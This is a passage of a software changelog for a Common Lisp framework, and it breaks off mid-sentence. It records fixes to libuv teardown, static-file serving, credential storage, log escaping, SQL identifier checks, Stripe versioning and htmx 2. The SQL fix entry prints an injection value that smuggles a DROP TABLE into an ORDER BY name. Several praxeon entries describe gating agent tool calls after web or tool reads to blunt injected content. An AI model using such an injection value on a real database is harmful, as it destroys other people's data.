  - **No revocation check.** This is the same as WinHTTP's and cl+ssl's defaults. Microsoft's
    "WinHTTP Security Considerations" says WinHTTP does not check revocation unless asked.
  - **Responses.** On Windows the request and response go through a new HTTP/1.1 reader with
    hard limits. A response outside the grammar or past a limit signals the new
    `aion/http-client:malformed-response`. That includes `Transfer-Encoding` with
    `Content-Length`, `Content-Length` values that disagree, a malformed chunk size, and a head
    over 256 KiB. The request is sent with `Connection: close` and `Accept-Encoding: identity`.
  - **`:ca-path` on Windows** takes one PEM file, not a directory.
  - **mbedTLS at run time.** `aion/http-client` now depends on `aion/tls` on Windows, so an https
    pinned request needs `mbedtls.dll`, built by `scripts/build-mbedtls.lisp`. A desktop bundle
    carries it already when `aion/tls` is loaded (#481).

- **Desktop bundles carry a pinned SQLite 3.54.1, and `scripts/build-desktop-app.lisp` stops
  if it has not been built** (#899). Every app that uses mnemosyne loads cl-sqlite. When the
  image being dumped has cl-sqlite's library open, the bundle now carries
  `vendor/sqlite/lib/libsqlite3.dylib` (macOS), `libsqlite3.so.0` (Linux) or `sqlite3.dll`
  (Windows), with `LICENSES/libsqlite3-LICENSE` (the name follows the file), and opens it from
  beside the executable at startup instead of the machine's copy. Before building such a
  bundle, run `sbcl --script scripts/build-sqlite.lisp` once per checkout, and again after
  `sqlite.pin` changes; without it the bundle build exits 3 and prints that command. The build
  writes `vendor/sqlite/BUILT-FROM` with the version and sha256 it used, and both scripts
  compare it with `sqlite.pin`. The build is from the tarball the new root file
  `sqlite.pin` names, with `SQLITE_THREADSAFE=1`, `SQLITE_ENABLE_MATH_FUNCTIONS` and
  `SQLITE_OMIT_LOAD_EXTENSION`, and without FTS5; an app that calls
  `sqlite3_load_extension` or uses FTS5 inside a bundle needs to carry its own SQLite. An app
  that already passes its own `libsqlite3`/`sqlite3.dll` to `--carry` keeps it, and the tree's
  build is not carried. The tree's suites and REPLs still use the system copy. Recorded as
  ADR-0013's 2026-10-24 amendment, which is Proposed. `scripts/carry-natives.lisp` exports
  `tree-sqlite-carry` and `sqlite-file-name`, and
  `carry-declared-libraries` takes `:tree-carries`. The build log's summary line counts the
  carried SQLite among the tree's libraries (`tree-natives.lisp`'s `carry-native-libraries`
  takes `:already-carried`, #912).

- **The Windows toolchain's SQLite DLL moves from 3.50.4 to 3.54.1** (#765).
  `scripts/versions.env`'s `SQLITE_VERSION`, `SQLITE_YEAR` and the two zip sha256 values
  changed; run `scripts/setup.ps1` again to install it. `upstream.sexp` now has one `SQLite`
  entry covering `sqlite.pin` and `versions.env`, in place of `SQLite (Windows)`.

- **aion/uv: `close-loop` frees a loop only when `uv_loop_close` succeeds** (#877). Before, it
  ignored `uv_loop_close`'s result and freed the loop even when libuv returned `UV_EBUSY`
  because a handle or request was still open on it, and libuv then used the freed memory. A
  handle opens a loop this way when it was created without being added to `loop-owned`. Now:
  - on `UV_EBUSY`, `close-loop` closes every handle `uv_walk` finds that is not already closing,
    runs the loop so their close callbacks fire, and calls `uv_loop_close` again, up to
    `aion/uv::*loop-close-attempts*` (4) calls in all. A handle closed this way gets no close
    callback, so its memory is not freed;
  - if the loop is still busy after that, `close-loop` leaves it unfreed, signals the new
    warning `aion/uv:loop-left-unfreed` (`loop-left-unfreed-loop`, `-code`, `-handles`, the
    last naming each remaining handle's kind), and returns `nil`. `aion/uv:loop-freed-p` stays
    `nil`, and a later `close-loop` tries again.

  An unhandled `loop-left-unfreed` prints as an ordinary Lisp warning on `*error-output*`. An
  app that logs can handle it and pass it to `aion/log`. `hyperion/server-uv:stop` (and
  `hyperion/server:stop` on `:uv`) does this: it logs a warning naming the shard, the libuv
  error code and the number of open handles, does not let the warning reach its caller, and
  keeps the unfreed loop for a later `stop`, as it does for a loop thread still in a handler.

- **Threads the frameworks create can be interrupted even when they were started while an
  interrupt was deferred** (#541). A new thread starts with its creator's signal mask. When an
  interrupt reached a thread inside `sb-sys:without-interrupts`, SBCL blocked the deferrable
  signals there until the step ended, and every thread made in that interval could never be
  interrupted: no `interrupt-thread`, no `destroy-thread`, and no `sb-ext:with-timeout` inside
  it. `hyperion/clack-handler-uv`'s `run` starts server-uv inside such a step (#444), so a
  Clack stop, a timer or Ctrl-C during the start left every server-uv worker and loop thread
  in that state for the server's life, and a handler's own `with-timeout` never fired. Now:
  - the new `aion/dynamic:unblock-interrupts` unblocks them, and is the first form of the
    threads that `aion/uv` (`start-loop-thread`), `aion/pool` (`make-pool`'s workers),
    `aion/schedule`, `aion/oauth`, `hyperion/server-uv`, `hyperion/server`,
    `hyperion/sidecar`, hyperion's dev watcher, `hyperion/clack-handler-uv`, `klio`'s
    watcher, `praxeon`'s observer, MCP client and stdio threads, Claude Code hook, web turn
    and workflow children create;
  - `aion/uv` now depends on `aion/dynamic`, which has no dependencies of its own.

  SBCL for Windows (a `:sb-safepoint` build) does not give a new thread its creator's signal
  mask, so the defect did not occur there; the call changes nothing on Windows. There,
  `interrupt-thread` and `with-timeout` reach an `aion/uv` loop thread only when `uv_run`
  returns to Lisp, so wake a loop with `aion/uv:submit` or `stop-loop-thread` instead.

  An app that starts its own threads from inside `sb-sys:without-interrupts`, or from code a
  caller may run inside it, can call `(aion/dynamic:unblock-interrupts)` first in each thread
  for the same reason. Five sites in `aion/windows`, `cons` and `hades` do not call it yet
  (#896).

- **hyperion/static serves only regular files, and serves some it used to refuse** (#687).
  `file-response` and `make-static-handler` now:
  - **refuse a FIFO, a device or a socket under the static root** with a 404, without reading
    from it. Before, a request for a FIFO blocked until something wrote to it, which under
    `server-uv` stopped the event loop, and a request for a device file ran the device's open.
    On Windows the names Windows opens as devices in any directory (`con`, `nul.txt`, `com1`,
    and the rest) are refused the same way;
  - **serve files from a root the server can search but not read** (mode `0111`). Before, every
    file there was refused;
  - **serve files from a Windows root reached through a junction, a `subst` drive or a mapped
    drive**, and on macOS a file that is also hard-linked from outside the root. Before, both
    were refused with a 404;
  - **take `ETag` and `Last-Modified` from the file that is sent**, read from its open handle.
    Before, a file replaced with one of the same size just after the open could be sent with
    the replacement's time, so a later request could get a 304 for bytes it never had.

  `hyperion/static:file-etag` returns NIL for a file that is not a regular file, and on Linux
  and macOS it reads the size and time with `stat` instead of opening the file.

- **`scripts/verify-bundle-macos.sh` fails a bundle in which a process loaded a libssl or
  libcrypto that the bundle does not carry** (#783). Before, it printed the OpenSSL libraries it
  saw as information only, and it counted every library whose path dyld printed as loaded. On
  current macOS dyld prints the path of Apple's `/usr/lib/libssl.48.dylib` and
  `/usr/lib/libcrypto.46.dylib` even for a process that never uses them, followed by
  `move loaded to delayed`. The script now judges each library by its last dyld state, through
  the new `scripts/check-dyld-log.lisp`, and names the process that loaded it. Apple's
  `/usr/lib` copy in `hyperion-view` passes, because WebKit loads it. An app whose image loads
  cl+ssl, for example through `aion/http-client`, reopens the build machine's OpenSSL at startup
  (#191), and its macOS bundle now fails this check until it carries libssl and libcrypto
  (`scripts/carry-natives.lisp`, `--carry`). The Coalton REPL example loads no OpenSSL, and the
  release note `desktop-release.yml` writes no longer says the macOS build needs Homebrew's
  OpenSSL.

- **aion/uv: `close-loop` no longer frees a loop whose thread is still running a callback, and
  `stop-loop-thread` signals when the thread does not exit in time** (#694). Before,
  `stop-loop-thread` timed out its wait silently, forgot the thread and returned. `close-loop`
  then freed the loop and its handles while the callback was still running, and libuv used
  the freed memory when the callback returned. Now:
  - `stop-loop-thread` (`:timeout`, 5 seconds by default; `nil` waits without a limit) returns
    `t` once the thread has exited. If the thread is still alive, it signals the new
    `aion/uv:loop-thread-still-running` (`loop-thread-still-running-loop`, `-thread`,
    `-timeout`) and keeps the thread recorded;
  - `(stop-loop-thread loop :wait nil)` only asks the thread to stop and returns `nil` at once.
    A caller that used `:timeout 0` for that should use this instead, because `:timeout 0` now
    signals whenever the thread has not already exited;
  - `close-loop` (new `:timeout`) refuses submissions from its first call. It frees the loop
    only after the thread has exited. Until then it signals `loop-thread-still-running` with
    two restarts: `aion/uv:wait-for-loop-thread`, which waits without a limit and then frees,
    and `aion/uv:leave-loop-unfreed`, which returns `nil` and leaves the loop unfreed. A later
    `close-loop` finishes the teardown, and `aion/uv:loop-freed-p` says whether it has;
  - `close-loop` called from a callback on the loop's own thread signals instead of freeing
    the loop it is running on.

  `close-loop` and `stop-loop-thread` therefore signal where they used to return. An app that
  wraps `close-loop` in `ignore-errors` now leaks a loop whose callback is still running,
  instead of corrupting memory.

  `hyperion/server-uv:stop` (and `hyperion/server:stop` on `:uv`) does not signal. When a loop
  thread is still in a handler after `*stop-wait-seconds*`, it:
  - logs a warning naming the shard and the thread;
  - leaves that loop closed but unfreed, and keeps it on the server;
  - still closes the other loops and stops the workers.
  A later `stop`, once the handler has returned, frees the kept loop. A `start` that fails
  partway logs a loop it cannot close, where it used to ignore the failure.

- **hades/credentials: on Linux, `store-credential`, `fetch-credential` and `delete-credential`
  use the Secret Service instead of always signalling `credential-store-unavailable`** (#357).
  Items go into the default collection of whichever program provides the Secret Service on the
  D-Bus session bus (GNOME Keyring, KeePassXC), under the libsecret schema
  `org.codelisperer.hades.Credential` with the attributes `service` and `account`, labelled
  "SERVICE (ACCOUNT)". It needs `libsecret-1.so.0` at run time (`libsecret-1-0` on Debian and
  Ubuntu); where that is missing, where there is no session bus, or where nothing provides the
  Secret Service, every call still signals `credential-store-unavailable`, and
  `credential-store-unavailable-reason` says which. When the keyring is locked, an operation on a
  desktop may ask the user to unlock it, as on macOS, and waits for the answer. Without a display
  (neither `DISPLAY` nor `WAYLAND_DISPLAY` set) it asks nothing and signals
  `credential-store-unavailable`. When the request is dismissed it also signals that, never
  `credential-not-found`. A stored value that is not UTF-8 text, which only another program can
  write, signals `credential-error` without its bytes. `credential-store-available-p` answers
  the first three without trying an operation and without prompting, and `credential-store-name`
  is "Secret Service". An app
  that treated Linux as having no store, for example by catching that condition to hide a
  setting, will now store the secret on a Linux desktop. An app shipped as an AppImage or other
  bundle should not bundle libsecret: the one the desktop installs is the one that talks to its
  keyring. A value is limited to 2560 UTF-8 bytes, as on Windows and macOS.

- **aion/log: every log entry is one physical line; the pretty layout escapes line breaks,
  control characters and backslashes** (#762). Before, a field value or message containing a
  line break continued the entry onto a new line, and text from outside the process could
  write a line that looked like a separate entry. In the pretty layout (`log:setup` with any
  `:env` other than `:prod` or `:staging`):
  - the message, the category and every field key and value are escaped;
  - a backslash is written as `\\`, so a Windows path such as `C:\new` now appears as
    `C:\\new`;
  - line feed, carriage return and tab are written as `\n`, `\r` and `\t`;
  - other control characters and U+2028 and U+2029 are written as `\u` and four hex digits.
  The JSON layout already escaped control characters, and now also writes U+0085, U+2028 and
  U+2029 as `\u` escapes. A script or test that reads pretty log text and expects raw line
  breaks, tabs or single backslashes there needs to undo the escapes. The rules are in
  `docs/logging.md`.

- **mnemosyne/query: a table, column, alias or function name and an ORDER BY direction are
  checked before they are written into SQL** (#860). These are written into the SQL text, not
  bound as parameters. Before, a string in such a position went in as it was, and the
  direction was only upcased, so a caller that put request text there had SQL injection:
  `:order-by (("name; DROP TABLE contacts; --" :asc))` rendered as
  `ORDER BY name; DROP TABLE contacts; -- ASC`. Now:
  - each dot-separated part of a name must be ASCII letters, digits and underscores, not
    starting with a digit, and the last part may be `*`;
  - a keyword such as `:created-at`, whose name has a hyphen, is refused as well, and so is a
    name written with its own quotes, such as `"\"MyTable\""`, or one containing `$`;
  - a direction must be `:asc` or `:desc` (or the string `asc` or `desc`, in any case);
  - an integer is accepted only where SQL gives it a meaning: a positive one as an ORDER BY
    or GROUP BY position, and a non-negative one as a SELECT constant, such as the 1 in
    `EXISTS (SELECT 1 ...)`;
  - anything else signals the new `mnemosyne/query:invalid-identifier`
    (`invalid-identifier-text`, `invalid-identifier-expected`, and `invalid-identifier-clause`,
    such as `:order-by` or `:from`) when the query is compiled, before anything reaches the
    database.

  A mixed-case or reserved name, which needs quoting, is written as `(:quoted "MyTable")`
  or `(:quoted "public" "MyTable")`. It renders `"public"."MyTable"`, with any `"` in a part
  doubled, and is accepted wherever a name stands. GROUP BY, ON CONFLICT and RETURNING take an
  expression as well as a name, so `(:raw "...")`, a function call or an operator works
  there.

  An app that wrote SQL text through a string identifier rewrites it:
  - a join in a FROM string, such as `:from ("a JOIN b ON …")`, becomes a `:join` clause;
  - an expression in a select item, such as `:select ("count(*)")`, becomes
    `(:raw "count(*)")` or `(:count :*)`;
  - a direction with more in it, such as `"DESC NULLS LAST"`, becomes the expression form
    `:order-by (((:raw "name DESC NULLS LAST")))`.

  `(:raw "…")` is the one way to write SQL text, and it is visible at the call site. Every caller
  in this tree already passes plain names: the suites of mnemosyne, mnemosyne/jobs,
  hyperion/session-db, hyperion/auth-db, praxeon/memory-db, praxeon/results-db, praxeon/retrieval
  and cons pass unchanged. mnemosyne/ddl's names are not affected.

- **hades/credentials: the live tests use the real credential store only when
  `OURANOS_TEST_REAL_CREDENTIAL_STORE=1` is set, and `scripts/verify-tree.lisp` on Windows, macOS
  and Linux fails unless that or `OURANOS_ALLOW_NO_CREDENTIAL_STORE=1` is set** (#357, #603). The
  live tests store, read and delete items in the Credential Manager or login Keychain of whoever
  runs them, or in the Secret Service keyring on Linux. CI sets the first variable, because a
  runner's store is discarded with the runner. Without it, `hades/credentials/tests` prints
  `BACKEND-CHECKS credential-store SKIPPED`, and the gate fails that skip unless
  `OURANOS_ALLOW_NO_CREDENTIAL_STORE=1` excuses it, the same way `OURANOS_ALLOW_NO_PG` excuses a
  skipped Postgres. An excused skip is listed under NOT COVERED and its checks are not in the
  total. On a developer's machine, set the first variable to run the live tests against your own
  store, or the second to skip them. The live tests touch only items whose service starts with
  `ouranos-test-hades-credentials/` and delete each one; a `leftovers` suite fails if any remains.
  On Linux, `scripts/with-secret-service.sh` runs them against a throwaway GNOME Keyring instead
  of your own (see the Secret Service entry above). The gate also now fails a suite that prints no
  `BACKEND-CHECKS` line for a backend it must report (`+required-backend-reports+`):
  `credential-store` for `hades/credentials/tests` on Windows, macOS and Linux, and `postgres` for
  the mnemosyne and praxeon database suites on every host. Before, a missing line passed, so a
  suite whose reporting broke went green with none of those checks run.

- **praxeon/image: `PRAXEON_IMAGE_API_KEY` is deprecated; set `PRAXEON_OPENAI_API_KEY`** (#758,
  part four). Its name does not say which vendor the key is for, and with a second image
  provider a Google key put there would be sent to OpenAI. The OpenAI image provider
  (`make-openai-images`, `openai-images-from-env`, `register-openai-image`) now reads
  `:api-key`, then `PRAXEON_OPENAI_API_KEY`, then `PRAXEON_IMAGE_API_KEY`. That last one still
  works and logs one warning naming `PRAXEON_OPENAI_API_KEY`. It will be removed in a later
  release. The order changed: before, `PRAXEON_IMAGE_API_KEY` was read first, so an app that
  sets both to different keys now uses the one in `PRAXEON_OPENAI_API_KEY`. The Google provider
  reads neither.

- **praxeon: `generate-image` is refused once a turn has read a web page or search results**
  (#827). `praxeon/image:register` and `register-openai-image` now pass
  `:requires-user-intent t` to `register-means`, because each image costs money. When the model
  asks for an image after `read-web-page` or `web-search` returned in the same turn, the call is
  not run and the model is told the user can ask for it in their next message. To keep the old
  behaviour, pass `:requires-user-intent nil`.
- **praxeon: a means registered with `:confirm` is refused, not held, once a turn has read a web
  page or search results** (#827). `register-means`'s `:requires-user-intent` defaults to true
  when `:confirm` is given, and that includes tools granted by `praxeon/mcp:grant-tools` with
  `:confirm`. Such a call after `read-web-page` or `web-search` returned in the same turn no
  longer reaches the app's `:on-hold` policy. Pass `:requires-user-intent nil` to
  `register-means` to have it held as before. `grant-tools` has no such option, so a granted
  tool with `:confirm` is always refused after a read.
- **praxeon/mcp: a tool granted by `grant-tools` counts as untrusted content** (#827). After a
  granted tool has run in a turn, a means registered with `:requires-user-intent t` or with
  `:confirm`, including another granted tool held for confirmation, is refused for the rest of
  the turn. For a server the app fully controls, pass the new `grant-tools` key
  `:untrusted nil`.
- **praxeon: registering `read-web-page` without `:allow` logs a warning** (#827), naming the
  risk and `praxeon/web-page:user-or-search-urls`. Pass `:allow` to `register-read-web-page` or
  `praxeon/web-page:register` to silence it.
- **praxeon: `read-web-page` and `web-search` run at most 3 times in one turn by default**
  (#827). Later calls in the turn are not run, and the model is told the limit. Pass
  `:max-per-turn` to `praxeon/web-page:register`, `register-read-web-page` or
  `praxeon/web-search:register` to change it, or `:max-per-turn nil` for no limit. Both means
  are now registered with `:untrusted t`, so a means with `:requires-user-intent t` is refused
  after either one has run in the turn.

- **hermes/blob: `put-blob` refuses metadata named `sha256`, and malformed metadata, with the new
  condition `blob-invalid-metadata`** (#810). `sha256`, in any case, is reserved for the checksum
  the S3 store now records. Names and values become request headers on S3, so a name must be a
  non-empty HTTP header token (ASCII letters, digits and ``!#$%&'*+-.^_`|~``), a value must be
  printable ASCII, and two names that differ only in case are refused, because they would be
  the same header. S3 expects a non-ASCII value RFC 2047-encoded; hermes does not encode, so
  encode one yourself or keep it in your own row. `blob-invalid-metadata-name` names the
  offending entry. The check runs on every store,
  so an app that passed `("sha256" . ...)` in `:metadata` to keep its own checksum must rename
  that entry; the store's own checksum is in `blob-meta-checksum`.

- **Native: the pinned libuv is 1.53.0** (#739), released 2026-09-24, in place of 1.52.1.
  `libuv.pin` names it with its sha256, and `scripts/build-libuv.lisp` builds it. A tree whose
  `vendor/libuv/` was built from 1.52.1 keeps loading that copy until it is rebuilt: delete
  `vendor/libuv/` and run `sbcl --script scripts/build-libuv.lisp`. A desktop bundle that carries
  `libuv.dll`, `libuv.so.1` or `libuv.1.dylib` carries the rebuilt copy only once it is rebuilt.
  `aion/uv:version` returns the version that loaded. On Windows the build now also links
  `synchronization`, because 1.53.0's `src/win/pipe.c` calls `WaitOnAddress`. The public
  struct layouts `aion/uv` writes by hand (`uv_buf_t`, `uv_stat_t`, `uv_dirent_t`,
  `uv_timespec_t`, `uv_stdio_container_t`, `uv_process_options_t`) did not change, and request
  structs keep their size: `UV_REQ_FIELDS` gives up one reserved pointer to a union of the same
  size in the private fields.

- **The Stripe backend sends `Stripe-Version: 2026-09-30.endive` on every request** (#734),
  where it sent no `Stripe-Version` before and Stripe answered in the version the account was
  created with. `hermes/payments:+stripe-api-version+` names the version. A webhook payload
  comes in the version of the webhook endpoint instead, so when an event's `api_version`
  differs, `verify-webhook` logs the warning "stripe webhook api_version differs from the pinned
  version", with `event-api-version` and `pinned-api-version` fields, and still parses the
  event. Stripe cannot change an existing endpoint's API version, so to stop the warning the
  app creates a new webhook endpoint at `2026-09-30.endive` and then disables the old one;
  Stripe's guide "Handle webhook versioning" gives the steps. Create it through the API with
  `api_version=2026-09-30.endive`: the Dashboard creates an endpoint only at the latest
  version, and a later version also differs from the pin and gets the warning. Both readers take the newer shape and fall back to the older one: the period
  end from `items.data[].current_period_end`, else the subscription's `current_period_end`, and
  an invoice's subscription from `parent.subscription_details.subscription`, else its top-level
  `subscription`.
- **A Stripe subscription's `subscription-current-period-end` is the earliest period end among
  its items** (#734), when its items carry one, which they do from `2025-03-31.basil`. Before,
  it was read only from the subscription's own `current_period_end`. An account or webhook
  endpoint on `2025-03-31.basil` or later does not send that field, so the period end read as 0
  and `subscription-grants-access-p` granted access on the status alone. A
  subscription whose items renew on different dates now stops granting access when the first
  item's period ends, unless a newer event or `subscription-state` brings a later one.

- **Toolchain: the pinned Coalton is `024d0a17`** (#697), upstream `main` of 2026-10-12, in
  place of `7915fad0`. `coalton.pin` names it, and `scripts/setup.sh` and `scripts/setup.ps1`
  fetch it and check an existing checkout out at it. Re-run the setup script, or run
  `git fetch origin && git checkout 024d0a17` in the Coalton checkout, then clear
  `~/.cache/common-lisp` and rebuild `bin/cons`; `scripts/check-coalton.lisp` says which
  Coalton loads. The framework needed no change. An app's own Coalton code may:
  - A discarded `Result` is now a full warning, which fails an ASDF build: a non-final form
    of a body, or the last form of a `when` or `unless` body or of `protect`'s cleanup, whose
    value is a `Result`. Handle it, or bind it with `(let _ = …)`.
    `docs/coalton-patterns.md` §8a shows the message.
  - A toplevel list left open at the end of a file is an error, where before it silently
    swallowed every form after it.
  - `error` takes only a `String`. `Signalable` and `result:ok-or-error` are removed, as are
    the identity `Into`/`Iso` instances, the `Cell` to `String` conversion and the tuple-swap
    conversions.
  - `unwrap`, `expect` and `error` signal a `Panic` condition that prints the message as
    written; it is no longer used as a `format` control string.
  - `coalton` now exports `need`, `protect` and `handle`, which can collide with an app's
    own definitions of those names in a package that uses `coalton`.

  An app that pins Coalton in its own build moves that pin to `024d0a17`.

- **praxeon/mcp on Windows: a local server's command must name an `.exe` or `.com` program;
  a `.bat` or `.cmd` file is refused** (#700). Local MCP servers are now started by
  `aion/windows:spawn-in-job`, which starts the server suspended inside its kill-on-close job
  object and with no console window, then lets it run, so every process the server starts is
  in the job too. Before, `sb-ext:run-program` started it and it was put in the job afterwards,
  so a process it started in that moment could outlive it. `spawn-in-job` refuses batch files
  with `aion/windows:process-not-started`, because `cmd.exe` would read the arguments by rules
  the quoting does not follow; the client logs the failure and the request fails as not run. A
  bare name was never found as a batch file (`run-program`'s `:search` does not look for one
  either), so only an app that gave the full path of a `.bat` or `.cmd`, for example
  `C:\...\npx.cmd`, is affected. Name the program the batch file runs instead, for example
  `node` with the script's path as its first argument.

- **hyperion/http: an app that looked up a form or query field by its percent-encoded name
  must use the decoded name** (#715). `form-param`, `form-params`, `query-param`,
  `query-params` and `form-alist` now decode names, so `(form-param body "en%3Awho")` no
  longer finds a field a browser posted as `en%3Awho`; `(form-param body "en:who")` does. The
  fix itself is under Fixed.

- **praxeon: a failed model, embedding or rerank request signals
  `praxeon/conditions:provider-request-failed`, and the response body is on the condition,
  not in its report or the log** (#719). The new condition is a subclass of
  `deliberation-failure`, so a handler for that still receives it. Its readers are
  `provider-request-failed-status`, `-error-type`, `-error-code` (read from the service's
  error JSON when the body parses as one, otherwise NIL) and `-body`. The report and
  `deliberation-failure-detail` now give the status, the type and code, and the body's length
  instead of the body, and the `llm request failed` warn line logs `status`, `error-type`,
  `error-code` and `body-length` fields. An app that read the service's explanation from the
  report, the detail or the log line reads it from `provider-request-failed-body`.

- **hyperion/assets: the vendored htmx is 2.0.11 and Alpine.js is 3.17.4** (#717), up from
  htmx 1.9.12 and Alpine.js 3.14.1. `(hyperion/assets:url :htmx)` now serves
  `htmx-d6fdc75f.min.js` and `(hyperion/assets:url :alpine)` serves `alpine-23251939.min.js`.
  An app that vendors its own htmx can drop its copy and load this one with
  `(:script :src (hyperion/assets:url :htmx))`. Hyperion never adds its own htmx to an app's
  page, so a page loads htmx twice only if the app includes it twice. htmx 2 is a breaking
  release; see the [htmx 1 to 2 migration guide](https://htmx.org/migration-guide-htmx-1/).
  What an app's own templates may hit:
  - **`hx-delete` sends its parameters in the query string and no body.** In 1.9.12 they were a
    urlencoded body. A handler that reads a DELETE's parameters with `hyperion/http:form-param`
    on `body-string` gets NIL; read them from the query string instead, or set
    `htmx.config.methodsThatUseUrlParams` to `["get"]` to restore the 1.x behaviour.
  - **`hyperion/csrf` sends an `hx-delete` form's token in a header.** A form whose
    `:hx-delete` or `:data-hx-delete` has a value when it renders gets an `hx-headers`
    attribute carrying `X-CSRF-Token`. It has no hidden `_csrf` field, which htmx 2 would put
    in the URL, unless the form's own `:method` changes state: then the field stays for the
    browser's native submission without htmx, and `hx-params="not _csrf"` keeps it out of the
    DELETE. A form whose `:hx-delete` is NIL when it renders is treated as an ordinary form.
    These no longer compile: a form with `:hx-delete` and its own `:hx-headers` or
    `:data-hx-headers` (move those to an element around the form, since htmx merges
    `hx-headers` from enclosing elements), and a form with `:method`, `:hx-delete` and
    `:hx-params`. An `hx-delete` on an element that is not a form gets no token from the
    injector, as before; give it `:hx-headers (hyperion/csrf:token-headers)`. Do not put an
    `hx-delete` button inside a POST form, because htmx 2 would put that form's hidden `_csrf`
    field in the URL.
  - **`hyperion/http:body-string` returns NIL for a request with neither Content-Length nor
    Transfer-Encoding**, without reading the stream. Before, it read to the end of the stream,
    and under Hunchentoot a bodiless htmx 2 DELETE waited 20 seconds for the socket timeout.
  - **Requests to another origin are refused** (`htmx.config.selfRequestsOnly` is true). Set it
    to false in the app's own `htmx-config` meta tag if an `hx-get` or `hx-post` names another
    origin.
  - **htmx's own extensions are no longer in the core file**, including SSE (`hx-sse`) and
    WebSockets (`hx-ws`). Hyperion uses none of them. An app that does vendors the 2.x
    extension itself; `hyperion/sse` on the server side is unchanged.
  - **`hx-on="event: …"` is gone**; write `hx-on:event-name` (for example
    `hx-on:htmx:before-request`). Nothing in this tree used the old form.
  - **Scrolling after a swap is instant** (`htmx.config.scrollBehavior` is `'instant'`, was
    `'smooth'`).

  Unchanged, and checked in a real browser by the new smoke test in the `hyperion/assets`
  suite: `hx-get`, `hx-post`, `hx-target`, the `outerHTML` and `innerHTML` swaps,
  `hx-swap-oob`, the `load`, `revealed` and `every` triggers, and the `HX-Trigger` response
  header. The interval parser `hyperion/update-ui:*poll-interval*` relies on (ms, s, m) is the
  same in 2.0.11. The event names `htmx:beforeRequest`, `htmx:afterRequest`, `htmx:sendError`,
  `htmx:timeout`, `htmx:configRequest` and `htmx:afterSwap`, and the `hx-request` attribute,
  are unchanged.

- **praxeon: an unrecognised tool-choice value signals `praxeon/conditions:unknown-tool-choice`,
  and the value is on the condition, not in its report or the log** (#727). Before, the
  message was `unknown tool-choice` followed by the value, and the `llm request failed` warn
  line logged it; a forced tool's name can come from a prompt. The new condition is a subclass
  of `deliberation-failure`, so a handler for that still receives it. Its reader is
  `unknown-tool-choice-value`. The report and `deliberation-failure-detail` now say what kind of
  value it was and its length, for example `unknown tool-choice: a list of 2 elements`. An app
  that read the value from the report, the detail or the log line reads it from
  `unknown-tool-choice-value`.

- **praxeon: the report of `praxeon/conditions:tool-choice-unsupported` no longer prints the
  tool choice** (#727). `complete` signals it inside the handler that writes the `llm request
  failed` warn line, so with the meta impl a forced `(:tool "name")` reached the log. The report
  now says what kind of value it was and its length, for example `a list of 2 elements`. The
  value is still in `tool-choice-unsupported-requested`; an app that read it from the report
  reads it there.

- **praxeon: `provider-request-failed-error-type` and `-error-code` are NIL unless the value is
  1 to 64 letters, digits, underscores, dots or hyphens** (#727). Both are logged, and a proxy
  between praxeon and the service can answer with its own error JSON, so a value with other
  characters could be text of its own. The value is still in `provider-request-failed-body`.

- **Toolchain: the pinned SBCL is 2.6.9** (#696). `scripts/versions.env` sets
  `SBCL_VERSION=2.6.9` and new `SBCL_SHA256_X86_64_LINUX`, `SBCL_SHA256_X86_64_WINDOWS` and
  `SBCL_SHA256_ARM64_WINDOWS` values, so a fresh install by `scripts/setup.sh` or
  `scripts/setup.ps1` gets 2.6.9 and refuses a 2.6.8 download. The Linux binary still needs
  glibc 2.38. A machine that already has SBCL is not upgraded by every script:
  - Linux: re-running `scripts/setup.sh` installs 2.6.9 alongside the older one.
  - macOS: `setup.sh` leaves Homebrew's SBCL alone; run `brew upgrade sbcl`.
  - Windows: `setup.ps1` leaves an installed SBCL alone. Install the 2.6.9 MSI over it, or
    uninstall the old one and re-run `setup.ps1`.

  Then clear `~/.cache/common-lisp` and rebuild `bin/cons`, which refuses to run under an SBCL
  other than the one that built it. An app that pins SBCL in its own CI or Dockerfile moves
  that pin to 2.6.9 to build against the same compiler the framework is tested on.

- **praxeon/memory-db: make the store over a mnemosyne pool when the app also uses the
  database** (#653). `make-db-memory-store` now takes a pool as well as a connection. Over a
  pool each store operation borrows a connection, and reads take no lock. A write on Postgres
  takes the store's lock after the connection. A write on SQLite runs in a transaction that
  begins IMMEDIATE, or a savepoint inside one already open, and holds the database's write lock
  in place of the store's lock, so an observer that waits for an app's transaction to commit
  holds nothing the app's next store write needs. Inside an app's `conn:with-transaction` that
  has not written yet, that transaction began deferred, so the store's write takes the write
  lock only at its first write, and if the observer commits in between, the write can fail
  with `SQLITE_BUSY` instead of waiting. `praxeon/observe` writes on a thread of its own, so it
  gets a connection of its own. Over one connection shared with the app, an app that held a
  transaction open while the observer wrote had that transaction committed by the observer's
  COMMIT on Postgres, so its rollback undid nothing, and the observer's writes were refused on
  SQLite (#651). A store call the app makes on its own thread inside its
  `conn:with-connection` on the same pool uses that connection and is part of its transaction.
  A store over one connection keeps working when nothing else uses that connection. On SQLite
  the store's own transactions (a window's, `supersede`'s and `forget-subject`'s) begin
  IMMEDIATE, so behind an app's write transaction they wait for the write lock, within
  mnemosyne's busy timeout (5000 ms by default), instead of failing with SQLITE_BUSY at once.
  `forget` clears the predecessor's link and deletes the observation in one transaction, so a
  pooled reader never sees both as current. An embedding a transaction computed before taking
  the lock is used only by the store whose embedder computed it, and `supersede` inside the
  transaction uses it instead of embedding the text again.

- **hyperion/auth-db: `make-db-auth` refuses to start unless the users table has the column
  `email_confirmed_at` and the tables `hyperion_email_tokens` and `hyperion_email_events`
  exist** (#690). Without them it signals `missing-email-tables`, whose report names the
  migrations to add: `users-email-confirmed-ddl` (an `ALTER TABLE … ADD COLUMN`),
  `email-tokens-ddl`, `email-tokens-hash-index-ddl`, `email-tokens-user-index-ddl`,
  `email-events-ddl` and `email-events-index-ddl`, in that order. `docs/migrations.md` section 5
  lists them as `make-migration` steps. The column is not in `users-ddl`, so a new timeline adds
  it with the same `ALTER` step as an existing one. Existing accounts start unconfirmed; to mark
  them confirmed, add `UPDATE hyperion_users SET email_confirmed_at = created_at WHERE
  email_confirmed_at IS NULL` after the `ALTER`. An app that uses none of the new functions
  below can pass `:require-email-tables nil` instead. `:ensure t` and `ensure-schema` create
  all of it. A store with its own table names passes `:tokens-table` and `:email-events-table`.

- **hyperion/static: `file-response`'s body is an open file stream, not a pathname** (#314).
  `file-response` now opens the file, reads back the path the open handle refers to
  (`F_GETPATH` on macOS, `/proc/self/fd` on Linux, `GetFinalPathNameByHandleW` on Windows) and
  serves it only when that path is under the root. Before, it checked the path and returned a
  pathname that the server opened later, so a directory replaced by a symbolic link in between
